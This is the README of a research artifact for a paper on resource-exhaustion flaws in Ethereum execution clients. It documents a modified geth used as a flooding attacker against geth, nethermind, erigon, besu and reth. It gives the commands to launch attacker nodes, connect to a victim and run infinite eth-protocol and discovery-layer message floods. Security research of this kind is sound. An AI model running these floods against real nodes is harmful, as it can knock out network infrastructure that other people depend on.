# Ethereum Execution-Client Message Flooding

This repository is the research artifact accompanying our paper on
**Detecting Resource Exhaustion Vulnerabilities in Ethereum
Execution Clients via Message Flooding**.

It ships a modified `go-ethereum` (v1.17.1, branch `release/1.17`) that
turns a geth node into a controllable attacker. The artifact targets the five major EL clients evaluated in the
paper — **geth**, **nethermind**, **erigon**, **besu**, and **reth** —
with per-client maximum-payload counts measured and encoded
in `eth_dos.sh`.

## Table of Contents

1. [Repository Layout](#repository-layout)
2. [Prerequisites](#prerequisites)
3. [Build](#build)
4. [Experiment Workflow](#experiment-workflow)
   - [Step 1 — Launch attacker nodes (`start_nodes.sh`)](#step-1--launch-attacker-nodes-start_nodessh)
   - [Step 2 — Connect to a victim (`add_peers.sh`)](#step-2--connect-to-a-victim-add_peerssh)
   - [Step 3 — Run an attack (`eth_dos.sh`)](#step-3--run-an-attack-eth_dossh)
   - [Step 4 — Stop and clean up](#step-4--stop-and-clean-up)
5. [Attack Command Reference](#attack-command-reference)
6. [Observing Results](#observing-results)
7. [Reproducibility Notes](#reproducibility-notes)

## Repository Layout

```
.
├── start_nodes.sh           # Launch / clean modified-geth attacker nodes (screen + geth)
├── add_peers.sh             # Dial the victim from each attacker via admin_addPeer RPC
├── eth_dos.sh               # Trigger a message-flooding against the victim
└── README.md
```


## Prerequisites

| Tool | Purpose | Notes |
| --- | --- | --- |
| Go ≥ 1.23 | Build the modified geth | `go.mod` pins 1.23-era APIs |
| `make` | Build driver | Wraps the standard geth Makefile |
| `screen` | Backgrounding attacker nodes | `start_nodes.sh` uses it by name |
| `curl` | Scripts talk JSON-RPC over HTTP | Any recent version |

The victim can be any stock client (geth, nethermind, erigon, besu,
reth). Only the attacker runs this modified codebase.

## Build

```bash
make all           # outputs ./build/bin/geth, ./build/bin/devp2p
```

## Experiment Workflow

The three scripts are designed to be used in the order below.

### Step 1 — Launch attacker nodes (`start_nodes.sh`)

`start_nodes.sh` brings up one or more attacker geth instances in
detached `screen` sessions. Each node `i` gets:

| Resource | Value |
| --- | --- |
| Data dir | `/home/ddos<i>` |
| P2P port | `10000 + i` |
| HTTP-RPC port | `10500 + i` |
| Authrpc port | `8550 + i` |
| Screen session | `geth_node<i>` |
| Flags | `--nodiscover --verbosity 5 --http --http.api web3,eth,net,txpool,engine,admin` |

`--nodiscover` prevents the attackers from leaking into the public
DHT; `--verbosity 5` captures the internal `DoS packet rate` log lines
the flooding loops emit.

```bash
./start_nodes.sh 1          # one node (#1)
./start_nodes.sh 1 10       # nodes 1 … 10 inclusive
./start_nodes.sh clean      # stop all sessions, remove /home/ddos*
./start_nodes.sh clean 5    # stop only node 5
```

> Adjust `BASE_DATADIR` in the script if `/home` is not writable in
> your environment.

### Step 2 — Connect to a victim (`add_peers.sh`)

Edit `PEER_ENODE` at the top of `add_peers.sh` and paste the victim's
full `enode://…@ip:port` URL. Then have each attacker dial it:

```bash
./add_peers.sh add 1 10     # admin_addPeer on nodes 1..10
./add_peers.sh add 3        # single node
./add_peers.sh check 1 10   # print the peer count reported by admin_peers
./add_peers.sh check 3
```

The `check` subcommand counts `"enode":` occurrences in the
`admin_peers` reply and is the simplest way to confirm the handshake
succeeded before launching an attack.

### Step 3 — Run an attack (`eth_dos.sh`)

Edit `PEER_ID` at the top of `eth_dos.sh` and set it to the victim's
64-hex-character node ID. Then invoke:

```bash
./eth_dos.sh <msg type> <clientname> <port>
```

| Argument | Meaning                                                   | Default |
| --- |-----------------------------------------------------------| - |
| `<msg type>` | Flooding message name (see reference below)               | — |
| `<clientname>` | Victim implementation — used to look up the payload count |  |
| `<port>` | Attacker node's HTTP-RPC port (e.g. `10501` for node 1)   | `10545` |

The script issues a single JSON-RPC call to the attacker; the attacker
enters an infinite send loop that terminates only when you kill the screen session.

Example — flood a nethermind victim with `NewPooledTransactionHashes`
via attacker node 1:

```bash
./eth_dos.sh newPooledTransactionHashesDoS nethermind 10501
```

Example — flood an erigon victim at maximum `NewBlockHashes` payload
via attacker node 2:

```bash
./eth_dos.sh newBlockHashesDoS erigon 10502
```

Example — discovery-v5 findnode flood against a node (no attacker geth
required; uses `cmd/devp2p`):

```bash
DOS_PARALLEL=8 ./eth_dos.sh findnodev5 enr:-Iu4QM...
```

Run `./eth_dos.sh help` for the full command listing.

### Step 4 — Stop and clean up

Tear down the attackers:

```bash
./start_nodes.sh clean
```

## Attack Command Reference

`eth_dos.sh` groups messages into four families.

### A. eth-protocol floods (count-parameterised)

Each campaign pre-builds a single oversized packet using the maximum
element count that the victim client accepts, then retransmits it in a
tight loop. Counts live in the `CLIENT_COUNTS` associative array at the
top of `eth_dos.sh` (see [Per-Client Payload Sizing](#per-client-payload-sizing)).

| Command | Wire message | Direction |
| --- | --- | --- |
| `newBlockHashesDoS` | `NewBlockHashes (0x01)` | push |
| `transactionsDoS` | `Transactions (0x02)` | push |
| `newPooledTransactionHashesDoS` | `NewPooledTransactionHashes (0x08)` | push |
| `pooledTransactionsDoS` | `PooledTransactions (0x0a)` | response shape |
| `blockHeadersDoS` | `BlockHeaders (0x04)` | response shape |
| `blockBodiesDoS` | `BlockBodies (0x06)` | response shape |
| `receiptsDoS` | `Receipts (0x10)` | response shape |
| `requestBlockHeaderDoS` | `GetBlockHeaders (0x03)` | request flood |
| `requestBodiesDoS` | `GetBlockBodies (0x05)` | request flood |
| `requestPooledTransactionsDoS` | `GetPooledTransactions (0x09)` | request flood |
| `requestReceiptsDoS` | `GetReceipts (0x0f)` | request flood |

### B. eth-protocol floods (no count)

Single-packet structures that cannot grow beyond the protocol shape:

| Command | Wire message |
| --- | --- |
| `newBlockDoS` | `NewBlock (0x07)` |
| `statusDoS` | `Status (0x00)` |
| `blockRangeUpdateDoS` | `BlockRangeUpdate (eth/69)` |
| `handshakeDoS` | repeated RLPx `Hello` |
| `pingDoS` | repeated RLPx `Ping` |

### C. Discovery-layer floods (via `devp2p`)

These do *not* require a running attacker geth. Second positional
argument is an `enr:…` or `enode://…` URL.

Continuous floods (Ctrl+C to stop; tune concurrency with
`DOS_PARALLEL=N`):

| Command | Protocol | Packet |
| --- | --- | --- |
| `pingv4` | discv4 | `PING` |
| `findnodev4` | discv4 | `FINDNODE` |
| `enrrequestv4` | discv4 | `ENRREQUEST` |
| `pingv5` | discv5 | `PING` |
| `findnodev5` | discv5 | `FINDNODE` |
| `talkv5` | discv5 | `TALKREQUEST` |

Single-request probes (print the reply and exit):

`pingv4-single`, `findnodev4-single`, `enrrequestv4-single`,
`pingv5-single`, `findnodev5-single`, `talkv5-single`.

### D. Control

| Command | Effect |
| --- | --- |
| `help` | Print the full usage text |


## Observing Results

The flooding loops log a `… DoS packet rate` line once per second via
the go-ethereum logger:

```
INFO [04-22|10:14:23.112] NewBlockHashesDoS message rate
  packetsLastSecond=42 ratePerSecond=42.00 totalMessages=1523
  avgRatePerSecond=41.72 duration=36.50
```

Because `start_nodes.sh` starts geth with `--verbosity 5`, these lines
are captured in the `screen` buffer. To tail them live:

```bash
screen -r geth_node1          # detach again with Ctrl-a d
# or capture to file:
screen -S geth_node1 -X hardcopy /tmp/geth_node1.log
```

On the **victim** side the observable signals are client-specific: CPU
saturation, disk I/O spikes, mempool growth. Record them with whatever metrics stack the
victim exposes (Prometheus, logs, `top`).

## Reproducibility Notes

- **Isolation.** Attackers use `--nodiscover` and a non-standard data
  directory (`/home/ddos<i>`) so they cannot leak onto mainnet. Always
  run the experiments against a private victim you control.
- **Authorisation.** This code is intended for use on testnets, local
  networks, or nodes whose operator has explicitly agreed to be
  targeted. Do not point it at unaffiliated production infrastructure.
- **Versions.** The paper's measurements were taken against the client
  versions listed in the per-client comments inside `eth_dos.sh`. 

